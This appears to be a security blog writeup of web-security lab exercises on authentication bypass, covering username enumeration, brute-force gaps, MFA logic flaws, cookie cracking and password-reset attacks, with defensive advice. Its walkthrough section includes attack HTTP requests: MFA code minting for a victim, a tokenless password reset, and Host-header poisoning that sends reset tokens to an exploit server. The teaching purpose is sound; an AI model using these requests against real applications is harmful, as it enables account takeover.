---
title: "Authentication Bypass: Enumeration, Brute Force, and MFA Gaps"
description: "How weak login flows leak valid usernames, how brute-force protections fall apart, and where multi-factor and reset logic can be bypassed."
category: "web-application"
date: 2026-02-21
tags: ["authentication", "brute-force", "mfa"]
featured: false
draft: false
---

Authentication is the front door of every web application, and it is rarely defeated by attacking the password hash directly. More often the login flow itself leaks which accounts exist, applies its protections inconsistently, or trusts state the client can edit. The labs behind this writeup cover password-based login, multi-factor authentication, and account recovery; together they show how small behavioral differences chain into full account takeover.

## Overview

Three themes run through this material. First, login endpoints are rich sources of information: error text, response timing, and lockout behavior can all confirm whether a username exists. Second, brute-force defenses are usually implemented as independent checks, and an attacker only needs one gap — a spoofable IP header, a counter that resets after a successful login, or an unlimited secondary endpoint. Third, multi-factor and recovery flows introduce state machines that are frequently enforced on the wrong side of the trust boundary.

## How it works

### Username enumeration

A login form should look identical for "no such user" and "wrong password", but implementations diverge. The obvious case returns `Invalid username` versus `Incorrect password`, turning the form into an oracle. A subtler variant keeps one generic sentence but adds a cosmetic difference — a missing full stop or trailing space — invisible to a human, trivial for automated comparison.

Timing provides another channel: a valid username triggers a password-hash comparison, while an invalid one returns early. A very long password amplifies the difference because hashing scales with input length.

Account lockout leaks the same fact in reverse: only a valid username eventually displays `You have made too many incorrect login attempts`, turning the anti-abuse control into the enumeration signal.

### Brute-force protections that do not compose

Effective protection must sit on the request path, not just in the UI. Common failures include IP blocking that ignores proxy headers, a failure counter that resets after any successful login, and lockout applied only to the login endpoint while password change or MFA verification stays unprotected. Lockout also catches the correct password, so the control doubles as a denial-of-service lever.

### MFA, persistent login, and recovery

MFA fails in two broad ways. In a simple bypass, the pre-authentication session is already sufficient to reach authenticated pages, so navigating directly to `/my-account` after the password step skips verification. In a logic flaw, the second step identifies the account using a client-controlled parameter such as `verify`, and the code is generated for whichever user that parameter names. An attacker can request a code for the victim, then brute-force it in a separate session.

Persistent-login cookies deserve the same scrutiny. A cookie of the form `base64(username + ":" + md5(password))` is both predictable and offline-crackable once stolen. Password reset links fail similarly when the token is optional, reusable, or not bound to the account; the hidden `username` field in the reset form is attacker-controlled input, not identity. Recovery emails built from the request `Host` header or `X-Forwarded-Host` can be pointed at an attacker-controlled server so the victim's token arrives in the wrong mailbox.

## Walkthrough highlights

Enumeration starts with a single captured request. In Burp Intruder, the username parameter becomes the payload position and a static invalid password is used for the first pass:

```http
POST /login HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=§candidate§&password=invalid
```

The timing variant rotates `X-Forwarded-For` alongside candidate usernames in a Pitchfork attack, using a very long password to amplify the hash delay. The valid account stands out by response time.

For broken 2FA logic, a GET request to the verification endpoint with the victim's name is enough to mint a code for that account:

```http
GET /login2?verify=carlos HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

The subsequent `POST /login2` can then be attacked with a four-digit payload set while keeping `verify=carlos`; the status changes from `200` to `302` on the correct code.

A stay-logged-in cookie can be attacked by reproducing its construction in Payload Processing: MD5 the candidate password, prefix the username and a colon, then Base64-encode. A cookie recovered through stored XSS decodes to `carlos:<REDACTED>` and can be cracked offline, turning script execution into a durable credential.

Password reset flaws are equally direct: removing the token from both the URL and the request body still resets the password:

```http
POST /forgot-password?temp-forgot-password-token= HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=carlos&new-password=<REDACTED>&confirm-new-password=<REDACTED>
```

Host-header poisoning instead targets the email generation step:

```http
POST /forgot-password HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-ID.exploit-server.net
Content-Type: application/x-www-form-urlencoded

username=carlos
```

The victim's reset link, containing `$TOKEN`, is delivered to the exploit server's access log, where it can be lifted and used against the real application.

## Detection and prevention

- Return one generic message and comparable timings for all failed logins, and perform a dummy hash even when the username does not exist.
- Rate-limit per account and source, trust forwarding headers only from known proxies, and never let one account's success clear another's failure budget.
- Enforce MFA server-side: mark the session as half-authenticated, restrict it to the verification endpoint, bind the pending challenge to the authenticated user, and limit verification attempts.
- Replace predictable persistent-login cookies with random, server-side, revocable tokens carrying `HttpOnly`, `Secure`, and `SameSite`.
- Generate reset tokens with a CSPRNG, store only their hash, enforce single use and expiry, validate at submission, and never derive links from client-controlled headers.
- Treat password-change and MFA endpoints as authentication surfaces with their own throttling.

## Key takeaways

- Enumeration is a side channel, not a single bug. Error text, timing, and lockout behavior must all be uniform.
- Brute-force protection is only as strong as its weakest entry point; secondary endpoints are commonly overlooked.
- Client-side state — hidden fields, cookies, and redirect targets — must never decide who the user is.
- Chaining matters: enumeration plus weak lockout, or a stolen cookie plus offline cracking, turns a low-severity quirk into account takeover.
